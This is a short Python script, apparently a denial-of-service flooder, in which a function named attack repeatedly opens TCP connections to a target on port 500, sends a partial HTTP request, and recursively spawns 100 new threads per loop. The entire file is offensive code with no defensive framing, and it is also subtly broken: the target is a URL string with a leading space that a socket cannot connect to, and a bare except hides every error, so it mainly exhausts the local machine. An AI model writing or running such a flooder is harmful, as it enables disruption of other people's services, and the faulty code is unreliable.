import socket
import threading

target = " http://127.0.0.1"
port = 500

def  attack():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((target,port))
            s.send(b"GET / HTTP/1.1")
            s.close()
        except:
            pass
        for i in range (100):
            thread = threading.Thread(target=attack)
            thread.start()